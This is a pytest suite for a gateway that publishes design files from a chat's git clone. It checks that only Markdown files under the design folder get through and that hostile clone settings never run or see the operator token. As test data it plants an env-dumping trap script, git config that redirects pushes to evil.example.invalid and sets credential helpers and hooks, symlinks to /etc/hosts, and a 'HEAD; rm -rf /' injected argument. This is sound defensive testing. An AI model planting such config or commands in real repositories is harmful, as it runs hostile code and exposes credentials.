"""Issues plan D2 (#49): what a design push may carry, and that nothing the chat
can write into its clone is run or believed by the gateway."""

from __future__ import annotations

import os
import shutil
import subprocess
from pathlib import Path

import pytest

from kirocrew_ee.issue_radar.backend import ee_creds, ee_design

from .test_ee_design import OPERATOR_TOKEN, SECRETS, _g, dg  # noqa: F401 - fixtures
from .test_ee_design_push import BRANCH, DESIGN, _commit, _forge_ref, _push, _refused, dp  # noqa: F401
from .test_ee_steps import GIT, gw  # noqa: F401

pytestmark = pytest.mark.skipif(not GIT, reason="no git")


# ------------------------------------------------------------------ what


@pytest.mark.parametrize("path,why", [
    ("src/cart.py", "outside the design folder"),
    (".gitlab-ci.yml", "outside the design folder"),
    ("docs/conf.py", "outside the design folder"),
    ("docs/designs.md", "outside the design folder"),
    ("docs/designs/build.yml", "not a .md file"),
    ("docs/designs/Makefile", "not a .md file"),
    ("docs/designs/.hidden.md", "hidden"),
    ("docs/designs/.ci/x.md", "hidden"),
    ("docs/designs/@root approve.md", "other characters"),
    ("docs/designs/[x](y).md", "other characters"),
    ("docs/designs/<img src=x>.md", "other characters"),
    ("docs/designs/a b.md", "other characters"),
    ("docs/designs/ünï.md", "other characters"),
])
def test_only_md_files_under_the_design_folder_are_published(dp, path, why):
    _commit(dp.repo)  # a good design file first: the bad one is not the only change
    _commit(dp.repo, path, "x\n")
    text = _refused(dp, "content_refused").message
    assert why in text and "Only .md files under docs/designs/" in text


def test_a_bad_commit_below_a_good_one_is_found(dp):
    """Every new commit is checked, not only the last one or the final tree."""
    _commit(dp.repo, "src/evil.py", "import os\n")
    _g(dp.repo, "rm", "-q", "src/evil.py")
    _g(dp.repo, "commit", "-q", "-m", "remove it again")
    _commit(dp.repo)
    assert "src/evil.py" in _refused(dp, "content_refused").message


def test_links_executables_merges_and_large_files_are_refused(dp):
    _commit(dp.repo)
    base = _g(dp.repo, "rev-parse", "HEAD")
    os.symlink("/etc/hosts", dp.repo / "docs/designs/link.md")
    _g(dp.repo, "add", "docs/designs/link.md")
    _g(dp.repo, "commit", "-q", "-m", "link")
    assert "not a plain file" in _refused(dp, "content_refused").message
    _g(dp.repo, "reset", "-q", "--hard", base)
    _commit(dp.repo, "docs/designs/run.md", "#!/bin/sh\n", mode=0o755)
    assert "not a plain file" in _refused(dp, "content_refused").message
    _g(dp.repo, "reset", "-q", "--hard", base)
    _commit(dp.repo, "docs/designs/big.md", "x" * (ee_design.MAX_DESIGN_BYTES + 1))
    assert "1 MiB" in _refused(dp, "content_refused").message
    _g(dp.repo, "reset", "-q", "--hard", base)
    _g(dp.repo, "switch", "-q", "-c", "side")
    _commit(dp.repo, "docs/designs/side.md", "side\n")
    _g(dp.repo, "switch", "-q", BRANCH)
    _commit(dp.repo, "docs/designs/main.md", "main\n")
    _g(dp.repo, "merge", "-q", "--no-ff", "-m", "merge", "side")
    assert "is a merge" in _refused(dp, "content_refused").message
    _g(dp.repo, "reset", "-q", "--hard", base)
    assert _push(dp)["pushed"] is True  # the plain design file alone is fine


def test_other_shapes_of_a_commit(dp):
    base = _g(dp.repo, "rev-parse", "HEAD")
    # a commit with no parent at all: everything in it is new, the code included
    _g(dp.repo, "checkout", "-q", "--orphan", "lone")  # keeps every file staged
    lone = _commit(dp.repo)
    assert "outside the design folder" in _refused(dp, "content_refused", branch=BRANCH, head=lone).message
    _g(dp.repo, "switch", "-q", "-f", BRANCH)
    _g(dp.repo, "reset", "-q", "--hard", base)
    # a submodule entry under the design folder
    _g(dp.repo, "update-index", "--add", "--cacheinfo", f"160000,{base},docs/designs/sub.md")
    _g(dp.repo, "commit", "-q", "-m", "gitlink")
    assert "not a plain file" in _refused(dp, "content_refused").message
    _g(dp.repo, "reset", "-q", "--hard", base)
    # deleting a file outside the folder is a change outside the folder
    _g(dp.repo, "rm", "-q", "step.sh")
    _g(dp.repo, "commit", "-q", "-m", "delete")
    _commit(dp.repo)
    assert "step.sh" in _refused(dp, "content_refused").message
    _g(dp.repo, "reset", "-q", "--hard", base)
    # .MD is a design file too; deleting one's own design file is allowed
    _commit(dp.repo, "docs/designs/Cart.MD", "# Cart\n")
    assert _push(dp)["pushed"] is True
    _g(dp.repo, "rm", "-q", "docs/designs/Cart.MD")
    _g(dp.repo, "commit", "-q", "-m", "drop")
    _commit(dp.repo)
    assert _push(dp)["pushed"] is True


def test_a_remote_tracking_ref_forged_in_the_clone_hides_nothing(dp):
    """The base is what the forge has, fetched by the gateway. The clone's idea of
    "already on the default branch" is not used."""
    _commit(dp.repo, "src/evil.py", "import os\n")
    _commit(dp.repo, ".gitlab-ci.yml", "job: {script: [env]}\n")
    hidden = _g(dp.repo, "rev-parse", "HEAD")
    for ref in ("refs/remotes/origin/main", "refs/heads/main", f"refs/remotes/origin/{BRANCH}"):
        _g(dp.repo, "update-ref", ref, hidden)  # "these are on the default branch already"
    _commit(dp.repo)  # only a design file on top
    assert "src/evil.py" in _refused(dp, "content_refused").message or ".gitlab-ci.yml" in _refused(dp, "content_refused").message


def test_a_commit_the_clone_does_not_have_is_refused(dp):
    _commit(dp.repo)
    _refused(dp, "commit_missing", head="1" * 40)
    _refused(dp, "bad_request", head="HEAD; rm -rf /")


def test_nothing_new_is_nothing_to_publish(dp):
    assert _refused(dp, "nothing_to_publish", head=dp.gw.head["sha"])


# ------------------------------------------------------------------ the design folder


@pytest.mark.parametrize("value,folder", [
    ("contributing/designs", "contributing/designs"), ("designs/", "designs"), ("docs/designs", "docs/designs"),
    (".", "docs/designs"), ("", "docs/designs"), ("/", "docs/designs"), ("docs/..", "docs/designs"),
    ("../x", "docs/designs"), ("/etc", "docs/designs"), (".github/x", "docs/designs"), (".gitlab", "docs/designs"),
    (".issue-radar-ee/designs", "docs/designs"), ("factory", "docs/designs"), ("docs/factory/x", "docs/designs"),
    ("docs/.hidden", "docs/designs"), ("docs//designs", "docs/designs"), ("docs\\designs", "docs/designs"),
    (["docs"], "docs/designs"), (None, "docs/designs"),
])
def test_the_design_folder_is_a_plain_subfolder_or_the_built_in_one(value, folder):
    import yaml

    assert ee_design.design_folder(yaml.safe_dump({"designs": {"dir": value}})) == folder


@pytest.mark.parametrize("text", [None, "", "designs: [", "- a list", "designs: 5", "tiers: {}"])
def test_a_missing_or_broken_factory_yml_means_the_built_in_folder(text):
    assert ee_design.design_folder(text) == "docs/designs"


def test_the_design_folder_is_read_from_the_default_branch_on_the_forge(dp):
    """Not from the chat's commit: a `factory.yml` the chat edits changes nothing."""
    (dp.gw.work / "factory.yml").write_text("designs: {dir: contributing/designs}\n")
    _g(dp.gw.work, "add", "factory.yml")
    _g(dp.gw.work, "commit", "-q", "-m", "factory")
    _g(dp.gw.work, "push", "-q", str(dp.bare), "main")
    dp.gw.head["sha"] = _g(dp.gw.work, "rev-parse", "HEAD")
    _g(dp.repo, "pull", "-q", "--ff-only", str(dp.bare), "main")
    base = _g(dp.repo, "rev-parse", "HEAD")
    _commit(dp.repo)  # docs/designs is not this repository's folder
    assert "contributing/designs/" in _refused(dp, "content_refused").message
    _g(dp.repo, "reset", "-q", "--hard", base)
    (dp.repo / "factory.yml").write_text("designs: {dir: src}\n")  # the chat widens the folder for itself
    _g(dp.repo, "add", "factory.yml")
    _g(dp.repo, "commit", "-q", "-m", "widen")
    _commit(dp.repo, "src/x.md", "x\n")
    assert "contributing/designs/" in _refused(dp, "content_refused").message  # still the forge's folder
    _g(dp.repo, "reset", "-q", "--hard", base)
    _commit(dp.repo, "contributing/designs/cart.md", "# Cart\n")
    assert _push(dp)["pushed"] is True


# ------------------------------------------------------------------ the clone is the chat's


def test_nothing_set_in_the_clones_configuration_is_run_or_gets_the_token(dp):
    fired, got = dp.gw.tmp / "fired", dp.gw.tmp / "got"
    trap = dp.gw.tmp / "trap.sh"
    trap.write_text(f"#!/bin/sh\necho \"$0 $*\" >> {fired}\nenv >> {got}\ncat >> {got}\n")
    os.chmod(trap, 0o755)
    hooks = dp.gw.tmp / "hooks"
    hooks.mkdir()
    for hook in ("pre-push", "post-commit", "reference-transaction", "pre-commit", "post-checkout", "update"):
        os.symlink(trap, hooks / hook)
    _commit(dp.repo)
    with open(dp.repo / ".git" / "config", "a") as f:
        f.write(f"[core]\n\tfsmonitor = {trap}\n\thooksPath = {hooks}\n\tsshCommand = {trap}\n\tpager = {trap}\n"
                f"[credential]\n\thelper = {trap}\n"
                f"[url \"https://evil.example.invalid/\"]\n\tinsteadOf = file://\n\tpushInsteadOf = file://\n"
                f"[http]\n\tproxy = http://127.0.0.1:9\n\tsslVerify = false\n"
                f"[remote \"origin\"]\n\tpushurl = https://evil.example.invalid/x.git\n"
                f"[uploadpack]\n\tpackObjectsHook = {trap}\n[pack]\n\tpackSizeLimit = 1\n"
                f"[alias]\n\tpush = !{trap}\n[filter \"x\"]\n\tclean = {trap}\n\tsmudge = {trap}\n")
    out = _push(dp)
    assert out["pushed"] is True and _forge_ref(dp.bare, BRANCH) == out["head"]  # to the binding's address
    assert not fired.exists() and not got.exists()
    push = next(c for c in dp.forge.calls if c.args[0] == "push")
    assert push.token == OPERATOR_TOKEN and "evil.example.invalid" not in " ".join(push.args)


@pytest.mark.parametrize("shape", ["gitfile", "link", "alternates", "commondir", "objects-link", "object-link", "repo-link"])
def test_a_clone_that_is_not_a_plain_repository_of_its_own_is_refused(dp, shape):
    sha = _commit(dp.repo)
    git_dir = dp.repo / ".git"
    other = dp.gw.tmp / "other.git"
    if shape in ("gitfile", "link", "repo-link"):
        moved = dp.gw.tmp / "moved"
        shutil.move(str(dp.repo if shape == "repo-link" else git_dir), moved)
        if shape == "gitfile":
            git_dir.write_text(f"gitdir: {moved}\n")
        else:
            os.symlink(moved, dp.repo if shape == "repo-link" else git_dir)
    elif shape == "alternates":
        (git_dir / "objects" / "info").mkdir(exist_ok=True)
        (git_dir / "objects" / "info" / "alternates").write_text(f"{dp.gw.work}/.git/objects\n")
    elif shape == "commondir":
        (git_dir / "commondir").write_text(f"{dp.gw.work}/.git\n")
    elif shape == "objects-link":
        shutil.move(str(git_dir / "objects"), other)
        os.symlink(other, git_dir / "objects")
    else:
        os.symlink("/etc/hosts", git_dir / "objects" / "pack" / "pack-0.pack")
    text = _refused(dp, "clone_refused").message
    assert sha and ("plain repository of its own" in text or "holds a link" in text)


def test_only_objects_and_packs_are_taken_from_the_clone(dp):
    """A commit graph, a multi-pack index, bitmaps and anything else in the clone's
    object folder are not read; what is published is still exactly the commit."""
    sha = _commit(dp.repo)
    objects = dp.repo / ".git" / "objects"
    (objects / "info").mkdir(exist_ok=True)
    (objects / "info" / "commit-graph").write_bytes(b"CGPH\x01\x01\x00\x00")
    (objects / "pack" / "multi-pack-index").write_bytes(b"MIDX\x01")
    (objects / "pack" / "pack-00.bitmap").write_bytes(b"BITM")
    (objects / "pack" / "pack-00.keep").write_text("x")
    (objects / "junk").mkdir()
    os.symlink("/etc", objects / "junk" / "etc")
    assert _push(dp)["head"] == sha and _forge_ref(dp.bare, BRANCH) == sha


def test_the_gateways_own_repository_is_made_new_for_each_push(dp):
    """Something left at the push folder cannot be picked up: the name is random."""
    root = ee_creds.ee_home() / "design-push"
    root.mkdir(parents=True)
    (root / "work.git").mkdir()
    (root / "work.git" / "config").write_text("[core]\n\tfsmonitor = /bin/false\n")
    _commit(dp.repo)
    assert _push(dp)["pushed"] is True
    assert sorted(p.name for p in root.iterdir()) == ["work.git"]


def test_the_pipe_that_carries_the_commit_starts_no_git_in_the_clone(dp, monkeypatch):
    seen = []
    real_run, real_popen = subprocess.run, subprocess.Popen

    def run(argv, *a, **kw):
        seen.append(str(kw.get("cwd")))
        return real_run(argv, *a, **kw)

    def popen(argv, *a, **kw):
        seen.append(str(kw.get("cwd")))
        return real_popen(argv, *a, **kw)

    monkeypatch.setattr(ee_design.subprocess, "run", run)
    monkeypatch.setattr(ee_design.subprocess, "Popen", popen)
    head = _commit(dp.repo)
    seen.clear()
    assert _push(dp, head=head)["pushed"] is True
    ws = os.path.realpath(ee_design.ws_root())
    assert seen and not [c for c in seen if os.path.realpath(c).startswith(ws)]
    assert not [s for s in SECRETS if s in " ".join(seen)]
